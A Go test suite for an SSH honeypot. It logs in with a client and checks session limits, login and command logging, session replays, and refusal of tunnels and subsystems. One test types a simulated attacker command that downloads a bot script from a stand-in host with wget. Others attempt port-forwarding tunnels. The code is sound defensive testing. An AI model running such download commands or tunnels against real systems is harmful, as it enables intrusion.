/*
©AngelaMos | 2026
server_test.go

Tests for the whole SSH honeypot, with a Go client that logs in to it

Some tests search the stacks of all goroutines for a function, to see whether a
session still has its handler or the shell waits for its client. They would
also find those of another test, so none of them may run in parallel.

Tests:
  One connection holds ten sessions, and a slot is free after a confirmed close
  A password or a proven key is a login, and asking about a key is none
  Commands are counted and published, and their exit status reaches the client
  Resizing never stalls the shell, and a replay shows what the client saw
  Ctrl-C only drops the line, and an endless key sequence ends the shell
  Subsystems and tunnels are refused and published
  Silent clients are dropped, and those that left cause no backlog of events

Connects to:
  server.go, shell.go - the code under test
  service.go (testkit) - runs the honeypot and sets the budget for events
*/

package sshd

import (
	"bytes"
	"crypto/ed25519"
	"crypto/rand"
	"encoding/json"
	"errors"
	"io"
	"net"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"golang.org/x/crypto/ssh"

	"github.com/CarterPerez-dev/hive/internal/config"
	"github.com/CarterPerez-dev/hive/internal/testkit"
	"github.com/CarterPerez-dev/hive/pkg/types"
)

const (
	rootPrompt    = "root@ubuntu-server:/root# "
	clientVersion = "SSH-2.0-paramiko_3.4.0"
)

type testServer struct {
	*testkit.Harness
	addr    string
	hostkey ssh.PublicKey
}

func startSSH(
	t *testing.T, configure ...func(h *testkit.Harness),
) *testServer {
	t.Helper()
	return startSSHWith(t, []ssh.Signer{newKey(t)}, configure...)
}

func startSSHWith(
	t *testing.T,
	hostkeys []ssh.Signer,
	configure ...func(h *testkit.Harness),
) *testServer {
	t.Helper()

	h := testkit.NewHarness(t)
	h.Config.SSH.Port = testkit.FreePort(t)
	for _, apply := range configure {
		apply(h)
	}

	svc := New(
		h.Config, h.Events, h.Logger, h.Tracker, h.Limiter, hostkeys,
	)
	return &testServer{
		Harness: h,
		addr:    h.Run(t, svc, h.Config.SSH.Port),
		hostkey: hostkeys[0].PublicKey(),
	}
}

func newKey(t *testing.T) ssh.Signer {
	t.Helper()

	_, private, err := ed25519.GenerateKey(rand.Reader)
	require.NoError(t, err)
	key, err := ssh.NewSignerFromKey(private)
	require.NoError(t, err)
	return key
}

func (s *testServer) login(t *testing.T) *ssh.Client {
	t.Helper()
	return s.loginOver(t, testkit.Dial(t, s.addr))
}

func (s *testServer) loginOver(
	t *testing.T, transport net.Conn,
) *ssh.Client {
	t.Helper()

	client, err := s.authenticate(t, transport, ssh.Password("toor"))
	require.NoError(t, err)
	return client
}

func (s *testServer) authenticate(
	t *testing.T, transport net.Conn, method ssh.AuthMethod,
) (*ssh.Client, error) {
	t.Helper()

	conn, chans, reqs, err := ssh.NewClientConn(
		transport, s.addr,
		&ssh.ClientConfig{
			User:            "root",
			Auth:            []ssh.AuthMethod{method},
			HostKeyCallback: ssh.FixedHostKey(s.hostkey),
			ClientVersion:   clientVersion,
		},
	)
	if err != nil {
		return nil, err
	}

	client := ssh.NewClient(conn, chans, reqs)
	t.Cleanup(func() { _ = client.Close() })
	return client, nil
}

func (s *testServer) awaitEnd(t *testing.T) {
	t.Helper()

	require.Eventually(t, func() bool {
		return s.Tracker.Count() == 0
	}, testkit.Timeout, testkit.Tick, "the session never ended")
}

func (s *testServer) recording(t *testing.T) (header, played string) {
	t.Helper()

	s.awaitEnd(t)
	files, err := filepath.Glob(
		filepath.Join(s.Config.Log.ReplayDir, "*.cast"),
	)
	require.NoError(t, err)
	require.Len(t, files, 1)
	content, err := os.ReadFile(files[0])
	require.NoError(t, err)

	header, frames, _ := strings.Cut(string(content), "\n")
	var output strings.Builder
	decoder := json.NewDecoder(strings.NewReader(frames))
	for decoder.More() {
		var frame [3]any
		require.NoError(t, decoder.Decode(&frame))
		if data, ok := frame[2].(string); ok && frame[1] == "o" {
			output.WriteString(data)
		}
	}
	return header, output.String()
}

func execute(t *testing.T, client *ssh.Client, cmd string) string {
	t.Helper()

	sess, err := client.NewSession()
	require.NoError(t, err)
	output, err := sess.Output(cmd)
	require.NoError(t, err)
	return string(output)
}

type screen struct {
	mu   sync.Mutex
	text bytes.Buffer
}

func (s *screen) Write(p []byte) (int, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.text.Write(p)
}

func (s *screen) String() string {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.text.String()
}

func (s *screen) await(t *testing.T, text string) {
	t.Helper()

	require.Eventually(t, func() bool {
		return strings.Contains(s.String(), text)
	}, testkit.Timeout, testkit.Tick, "%q never appeared", text)
}

type shellClient struct {
	*ssh.Session
	screen
	stdin io.Writer
}

func openShell(t *testing.T, client *ssh.Client) *shellClient {
	t.Helper()

	sess, err := client.NewSession()
	require.NoError(t, err)
	shell := &shellClient{Session: sess}
	sess.Stdout = &shell.screen
	shell.stdin, err = sess.StdinPipe()
	require.NoError(t, err)
	require.NoError(t, sess.RequestPty(
		"xterm", 40, 120, ssh.TerminalModes{},
	))
	require.NoError(t, sess.Shell())
	return shell
}

func (s *shellClient) enter(t *testing.T, line, answer string) {
	t.Helper()

	_, err := io.WriteString(s.stdin, line+"\r")
	require.NoError(t, err)
	s.await(t, answer)
}

func sessionHandlers() int {
	return strings.Count(
		testkit.Stacks(), "sshd.(*SSHService).handleSession(",
	)
}

func TestOpenSessionsPerConnectionAreLimited(t *testing.T) {
	client := startSSH(t).login(t)

	open := make([]*ssh.Session, config.DefaultMaxSSHSessions)
	for i := range open {
		var err error
		open[i], err = client.NewSession()
		require.NoError(t, err)
	}

	_, err := client.NewSession()
	var refused *ssh.OpenChannelError
	require.ErrorAs(t, err, &refused)
	assert.Equal(t, ssh.ConnectionFailed, refused.Reason)
	assert.Equal(t, "open failed", refused.Message)

	require.NoError(t, open[0].Close())
	require.Eventually(t, func() bool {
		sess, err := client.NewSession()
		return err == nil && sess.Close() == nil
	}, testkit.Timeout, testkit.Tick, "a closed session frees its slot")
}

func TestFinishedSessionsReleaseTheirHandler(t *testing.T) {
	client := startSSH(t).login(t)

	for range 3 * config.DefaultMaxSSHSessions {
		assert.Equal(t, "root\n", execute(t, client, "whoami"))
	}

	require.Eventually(t, func() bool {
		return sessionHandlers() == 0
	}, testkit.Timeout, testkit.Tick, "handlers of closed sessions remain")
}

type pausedConn struct {
	net.Conn
	mu sync.Mutex
}

func (c *pausedConn) Read(p []byte) (int, error) {
	n, err := c.Conn.Read(p)
	c.mu.Lock()
	defer c.mu.Unlock()
	return n, err
}

func TestSessionKeepsItsSlotUntilTheClientConfirmsTheClose(t *testing.T) {
	s := startSSH(t)
	conn := &pausedConn{Conn: testkit.Dial(t, s.addr)}
	client := s.loginOver(t, conn)

	ch, _, err := client.OpenChannel("session", nil)
	require.NoError(t, err)

	conn.mu.Lock()
	_, err = ch.SendRequest("exec", false, ssh.Marshal(
		struct{ Command string }{"id"},
	))
	require.NoError(t, err)
	assert.Never(t, func() bool {
		return sessionHandlers() == 0
	}, 15*testkit.Tick, testkit.Tick)
	conn.mu.Unlock()

	require.Eventually(t, func() bool {
		return sessionHandlers() == 0
	}, testkit.Timeout, testkit.Tick)
}

type publicHalf struct{ ssh.Signer }

func (publicHalf) Sign(io.Reader, []byte) (*ssh.Signature, error) {
	return nil, errors.New("no private key")
}

func TestLoginsNameWhatTheClientProved(t *testing.T) {
	key := newKey(t)
	publicKey := strings.TrimSpace(
		string(ssh.MarshalAuthorizedKey(key.PublicKey())),
	)

	for name, tt := range map[string]struct {
		method ssh.AuthMethod
		want   map[string]string
	}{
		"password": {ssh.Password("toor"), map[string]string{
			"auth_method": "password", "password": "toor",
		}},
		"blank password": {ssh.Password(""), map[string]string{
			"auth_method": "password", "password": "",
		}},
		"key": {ssh.PublicKeys(key), map[string]string{
			"auth_method": "publickey", "public_key": publicKey,
			"fingerprint": ssh.FingerprintSHA256(key.PublicKey()),
		}},
	} {
		t.Run(name, func(t *testing.T) {
			s := startSSH(t)
			logins := s.Bus.Subscribe(10, config.TopicAuth)
			client, err := s.authenticate(
				t, testkit.Dial(t, s.addr), tt.method,
			)
			require.NoError(t, err)
			require.NoError(t, client.Close())
			s.awaitEnd(t)

			require.Len(t, logins, 1)
			ev := <-logins
			assert.Equal(t, types.EventLoginSuccess, ev.EventType)
			var captured map[string]string
			require.NoError(t, json.Unmarshal(ev.ServiceData, &captured))
			tt.want["username"] = "root"
			tt.want["client_version"] = clientVersion
			assert.Equal(t, tt.want, captured)
		})
	}
}

func TestAskingForAKeyIsNoLogin(t *testing.T) {
	s := startSSH(t)
	logins := s.Bus.Subscribe(10, config.TopicAuth)
	ended := make(chan *types.Session, 1)
	s.Tracker.SetOnEnd(func(sess *types.Session) { ended <- sess })

	_, err := s.authenticate(
		t, testkit.Dial(t, s.addr),
		ssh.PublicKeys(publicHalf{newKey(t)}),
	)
	require.ErrorContains(t, err, "no private key")

	assert.False(t, (<-ended).LoginSuccess)
	assert.Empty(t, logins)
}

func TestEveryCommandIsCounted(t *testing.T) {
	s := startSSH(t)
	ended := make(chan *types.Session, 1)
	s.Tracker.SetOnEnd(func(sess *types.Session) { ended <- sess })

	client := s.login(t)
	execute(t, client, "id")
	execute(t, client, "uname -a")

	shell := openShell(t, client)
	_, err := io.WriteString(shell.stdin, "whoami\r\n\r\nexit\r\n")
	require.NoError(t, err)
	require.NoError(t, shell.Wait())
	require.NoError(t, client.Close())

	sess := <-ended
	assert.Equal(t, 4, sess.CommandCount)
	assert.True(t, sess.LoginSuccess)
	assert.Equal(t, "root", sess.Username)
}

func TestExitStatusReachesTheClient(t *testing.T) {
	client := startSSH(t).login(t)

	command, err := client.NewSession()
	require.NoError(t, err)
	var failed *ssh.ExitError
	require.ErrorAs(t, command.Run("nosuchcommand"), &failed)
	assert.Equal(t, 127, failed.ExitStatus())

	shell := openShell(t, client)
	shell.enter(t, "cat /nonexistent", "No such file or directory")
	shell.enter(t, "exit", "logout")
	require.ErrorAs(t, shell.Wait(), &failed)
	assert.Equal(t, 1, failed.ExitStatus())
}

func TestResizingDoesNotStallTheShell(t *testing.T) {
	for _, resizes := range []int{0, 10, 16, 17, 40} {
		t.Run(strconv.Itoa(resizes), func(t *testing.T) {
			s := startSSH(t)
			client := s.login(t)
			shell := openShell(t, client)
			for range resizes {
				require.NoError(t, shell.WindowChange(30, 100))
			}

			shell.enter(t, "nproc", "\r\n2\r\n")
			require.NoError(t, client.Close())
			s.awaitEnd(t)
		})
	}
}

func TestResizingWhileTheClientDoesNotRead(t *testing.T) {
	s := startSSH(t)
	client := s.login(t)
	ch, reqs, err := client.OpenChannel("session", nil)
	require.NoError(t, err)
	go ssh.DiscardRequests(reqs)
	_, err = ch.SendRequest("shell", true, nil)
	require.NoError(t, err)

	const toStartOfLine = "\x01"
	redrawnWithEveryKey := strings.Repeat("x", 2000) + toStartOfLine
	_, err = io.WriteString(ch,
		redrawnWithEveryKey+strings.Repeat("y", 1500),
	)
	require.NoError(t, err)
	require.Eventually(t, func() bool {
		return strings.Contains(
			testkit.Stacks(), "ssh.(*window).reserve(",
		)
	}, testkit.Timeout, testkit.Tick, "the shell must wait for the client")
	for range 40 {
		_, err = ch.SendRequest("window-change", false, ssh.Marshal(
			struct{ Cols, Rows, Width, Height uint32 }{100, 30, 0, 0},
		))
		require.NoError(t, err)
	}

	var output screen
	go func() { _, _ = io.Copy(&output, ch) }()
	_, err = io.WriteString(ch, "\rnproc\r")
	require.NoError(t, err)
	output.await(t, "\r\n2\r\n")
}

func TestLinesWrapAtTheWidthOfTheWindow(t *testing.T) {
	shell := openShell(t, startSSH(t).login(t))
	line := "echo " + strings.Repeat("a", 75)
	shell.enter(t, line, rootPrompt+line+"\r\n")

	const narrower = 80
	require.NoError(t, shell.WindowChange(24, narrower))
	_, err := shell.SendRequest("env", true, nil)
	require.NoError(t, err)
	_, err = io.WriteString(shell.stdin, "\r")
	require.NoError(t, err)

	fits := narrower - len(rootPrompt)
	shell.enter(t, line,
		rootPrompt+line[:fits]+"\r\n"+line[fits:]+"\r\n",
	)
}

func TestReplayShowsWhatTheClientSaw(t *testing.T) {
	s := startSSH(t)
	client := s.login(t)
	shell := openShell(t, client)
	shell.enter(t, "wget http://evil.example/bot.sh", "unable to resolve")
	require.NoError(t, shell.WindowChange(50, 90))
	shell.enter(t, "exit", "logout\r\n")
	_ = shell.Wait()
	require.NoError(t, client.Close())

	header, played := s.recording(t)
	assert.Contains(t, header, `"width":120,"height":40`)
	assert.Contains(t, played,
		rootPrompt+"wget http://evil.example/bot.sh\r\n",
	)
	assert.Equal(t, shell.String(), played)
}

func TestReplayOfSingleCommandsNamesThem(t *testing.T) {
	s := startSSH(t)
	client := s.login(t)
	assert.Equal(t, "root\n", execute(t, client, "whoami"))
	assert.Equal(t, "2\n", execute(t, client, "nproc"))
	require.NoError(t, client.Close())

	_, played := s.recording(t)
	assert.Equal(t,
		rootPrompt+"whoami\r\nroot\r\n"+rootPrompt+"nproc\r\n2\r\n",
		played,
	)
}

func TestReplayHoldsEveryShellOfAConnection(t *testing.T) {
	s := startSSH(t)
	client := s.login(t)
	first, second := openShell(t, client), openShell(t, client)
	first.enter(t, "uptime", "load average")
	first.enter(t, "exit", "logout")
	second.enter(t, "id", "uid=0(root)")
	second.enter(t, "exit", "logout")
	require.NoError(t, client.Close())

	_, played := s.recording(t)
	assert.Contains(t, played, "load average")
	assert.Contains(t, played, "uid=0(root)")
}

func TestLoginAloneLeavesNoReplay(t *testing.T) {
	s := startSSH(t)
	require.NoError(t, s.login(t).Close())
	s.awaitEnd(t)

	files, err := os.ReadDir(s.Config.Log.ReplayDir)
	require.NoError(t, err)
	assert.Empty(t, files)
}

func TestTerminalSizeIsKeptPlausible(t *testing.T) {
	tests := []struct {
		name       string
		cols, rows uint32
		want       string
	}{
		{"ordinary", 132, 43, `"width":132,"height":43`},
		{"none", 0, 0, `"width":80,"height":24`},
		{"absurd", 1 << 31, 1<<32 - 1, `"width":1000,"height":500`},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := startSSH(t)
			client := s.login(t)
			ch, reqs, err := client.OpenChannel("session", nil)
			require.NoError(t, err)
			go ssh.DiscardRequests(reqs)
			ok, err := ch.SendRequest("pty-req", true, ssh.Marshal(struct {
				Term                      string
				Cols, Rows, Width, Height uint32
				Modes                     string
			}{"xterm", tt.cols, tt.rows, 0, 0, ""}))
			require.NoError(t, err)
			require.True(t, ok)

			var output screen
			go func() { _, _ = io.Copy(&output, ch) }()
			_, err = ch.SendRequest("shell", true, nil)
			require.NoError(t, err)
			_, err = io.WriteString(ch, "nproc\r")
			require.NoError(t, err)
			output.await(t, rootPrompt+"nproc\r\n2\r\n")
			require.NoError(t, client.Close())

			header, _ := s.recording(t)
			assert.Contains(t, header, tt.want)
		})
	}
}

func TestPastedCommandRuns(t *testing.T) {
	s := startSSH(t)
	commands := s.Bus.Subscribe(1, config.TopicCommand)
	shell := openShell(t, s.login(t))
	shell.enter(t, "\x1b[200~nproc\r\x1b[201~", "\r\n2\r\n")
	assert.Contains(t,
		string(testkit.Next(t, commands).ServiceData), `"nproc"`,
	)
	shell.enter(t, "whoami", "\r\nroot\r\n")
}

func TestInterruptOnlyDropsTheLine(t *testing.T) {
	s := startSSH(t)
	commands := s.Bus.Subscribe(10, config.TopicCommand)
	shell := openShell(t, s.login(t))
	shell.enter(t, "arch", "\r\nx86_64\r\n")
	shell.enter(t, "reboot\x03nproc", "\r\n2\r\n")
	assert.Contains(t, shell.String(),
		rootPrompt+"reboot^C\r\n"+rootPrompt+"nproc\r\n2\r\n",
	)

	const arrowUp = "\x1b[A"
	shell.enter(t, "\x03"+arrowUp+arrowUp, "^C\r\n"+rootPrompt+"nproc")
	shell.enter(t, "exit", "logout")
	for _, command := range []string{"arch", "nproc", "arch", "exit"} {
		assert.Contains(t,
			string(testkit.Next(t, commands).ServiceData),
			strconv.Quote(command),
		)
	}
}

func TestEndlessKeySequenceEndsTheShell(t *testing.T) {
	shell := openShell(t, startSSH(t).login(t))
	ended := make(chan struct{})
	go func() {
		_ = shell.Wait()
		close(ended)
	}()

	_, err := io.WriteString(
		shell.stdin, "\x1b["+strings.Repeat("1", 1000),
	)
	require.NoError(t, err)
	select {
	case <-ended:
	case <-time.After(testkit.Timeout):
		t.Error("the shell never stops looking for the end of the key")
	}
}

func TestSubsystemIsRefusedAndReported(t *testing.T) {
	s := startSSH(t)
	commands := s.Bus.Subscribe(1, config.TopicCommand)
	sess, err := s.login(t).NewSession()
	require.NoError(t, err)

	require.Error(t, sess.RequestSubsystem("sftp"))
	ev := testkit.Next(t, commands)
	assert.Equal(t, types.EventCommand, ev.EventType)
	assert.JSONEq(t,
		`{"command": "subsystem sftp", "hostname": "ubuntu-server"}`,
		string(ev.ServiceData),
	)
}

func TestTunnelsAreRefusedAndReported(t *testing.T) {
	s := startSSH(t)
	exploits := s.Bus.Subscribe(2, config.TopicExploit)
	client := s.login(t)

	_, err := client.Dial("tcp", "10.0.0.5:3306")
	require.Error(t, err)
	assert.JSONEq(t,
		`{"tunnel": "direct-tcpip", "host": "10.0.0.5", "port": 3306}`,
		string(testkit.Next(t, exploits).ServiceData),
	)

	_, err = client.Listen("tcp", "0.0.0.0:4444")
	require.Error(t, err)
	assert.JSONEq(t,
		`{"tunnel": "tcpip-forward", "host": "0.0.0.0", "port": 4444}`,
		string(testkit.Next(t, exploits).ServiceData),
	)
}

func TestUnsupportedRequestsAreRefused(t *testing.T) {
	client := startSSH(t).login(t)
	ch, reqs, err := client.OpenChannel("session", nil)
	require.NoError(t, err)
	go ssh.DiscardRequests(reqs)

	for _, step := range []struct {
		request  string
		accepted bool
	}{
		{"x11-req", false},
		{"env", true},
		{"shell", true},
		{"shell", false},
		{"exec", false},
	} {
		accepted, err := ch.SendRequest(step.request, true, nil)
		require.NoError(t, err)
		assert.Equal(t, step.accepted, accepted, step.request)
	}

	accepted, _, err := client.SendRequest("keepalive@x", true, nil)
	require.NoError(t, err)
	assert.False(t, accepted)
}

func TestSilentClientIsDropped(t *testing.T) {
	s := startSSH(t, func(h *testkit.Harness) {
		h.Config.Timeouts.Login = testkit.Limit
	})
	testkit.RequireClosed(t, testkit.Dial(t, s.addr))
	s.awaitEnd(t)
}

func TestLoginLiftsTheLoginLimit(t *testing.T) {
	s := startSSH(t, func(h *testkit.Harness) {
		h.Config.Timeouts.Login = testkit.Limit
	})
	client := s.login(t)

	time.Sleep(testkit.Limit * 3 / 2)
	assert.Equal(t, "root\n", execute(t, client, "whoami"))
}

func TestIdleShellIsDropped(t *testing.T) {
	s := startSSH(t, func(h *testkit.Harness) {
		h.Config.SSH.Timeout = testkit.Limit
	})
	shell := openShell(t, s.login(t))
	shell.enter(t, "nproc", "\r\n2\r\n")
	entered := time.Now()
	_ = shell.Wait()
	assert.Less(t, time.Since(entered), testkit.Timeout/2)
	s.awaitEnd(t)
}

func TestLostClientLeavesNoBacklog(t *testing.T) {
	const burst = 20
	s := startSSH(t, func(h *testkit.Harness) {
		h.LimitEvents(t, time.Hour, burst)
	})
	commands := s.Bus.Subscribe(1000, config.TopicCommand)

	client := s.login(t)
	shell := openShell(t, client)
	_, err := io.WriteString(shell.stdin, strings.Repeat("id\r", 500))
	require.NoError(t, err)
	require.NoError(t, client.Close())

	s.awaitEnd(t)
	assert.Greater(t, len(commands), burst/2)
	assert.LessOrEqual(t, len(commands), burst)
}

func TestTunnelsOfALostClientLeaveNoBacklog(t *testing.T) {
	const burst, tunnels = 20, 1000
	s := startSSH(t, func(h *testkit.Harness) {
		h.LimitEvents(t, 100*time.Millisecond, burst)
	})
	exploits := s.Bus.Subscribe(tunnels, config.TopicExploit)

	client := s.login(t)
	target := ssh.Marshal(struct {
		Host       string
		Port       uint32
		OriginHost string
		OriginPort uint32
	}{"10.0.0.5", 3306, "127.0.0.1", 40000})
	for range tunnels {
		go func() {
			_, _, _ = client.OpenChannel("direct-tcpip", target)
		}()
	}
	require.Eventually(t, func() bool {
		return len(exploits) > burst
	}, testkit.Timeout, testkit.Tick)
	require.NoError(t, client.Close())

	s.awaitEnd(t)
	assert.Less(t, len(exploits), tunnels/2)
}

var remoteForward = ssh.Marshal(struct {
	Host string
	Port uint32
}{"0.0.0.0", 4444})

func TestRequestsWithAReplyOnlyWaitForTheBudget(t *testing.T) {
	const burst, requests = 5, 15
	s := startSSH(t, func(h *testkit.Harness) {
		h.LimitEvents(t, testkit.Tick, burst)
	})
	exploits := s.Bus.Subscribe(requests, config.TopicExploit)

	client := s.login(t)
	for range requests {
		accepted, _, err := client.SendRequest(
			"tcpip-forward", true, remoteForward,
		)
		require.NoError(t, err)
		assert.False(t, accepted)
	}
	assert.Len(t, exploits, requests)
}

func TestRequestsWithoutAReplyEndWithTheBudget(t *testing.T) {
	const burst = 20
	for request, send := range map[string]func(
		client *ssh.Client, ch ssh.Channel,
	) error{
		"tcpip-forward": func(client *ssh.Client, _ ssh.Channel) error {
			_, _, err := client.SendRequest(
				"tcpip-forward", false, remoteForward,
			)
			return err
		},
		"subsystem": func(_ *ssh.Client, ch ssh.Channel) error {
			_, err := ch.SendRequest("subsystem", false, ssh.Marshal(
				struct{ Name string }{"sftp"},
			))
			return err
		},
	} {
		t.Run(request, func(t *testing.T) {
			s := startSSH(t, func(h *testkit.Harness) {
				h.LimitEvents(t, time.Hour, burst)
			})
			reported := s.Bus.Subscribe(
				1000, config.TopicExploit, config.TopicCommand,
			)

			client := s.login(t)
			ch, reqs, err := client.OpenChannel("session", nil)
			require.NoError(t, err)
			go ssh.DiscardRequests(reqs)
			require.NoError(t, send(client, ch))
			assert.Equal(t, "root\n", execute(t, client, "whoami"))
			for range 500 {
				if send(client, ch) != nil {
					break
				}
			}

			s.awaitEnd(t)
			assert.Greater(t, len(reported), burst/2)
			assert.LessOrEqual(t, len(reported), burst)
		})
	}
}
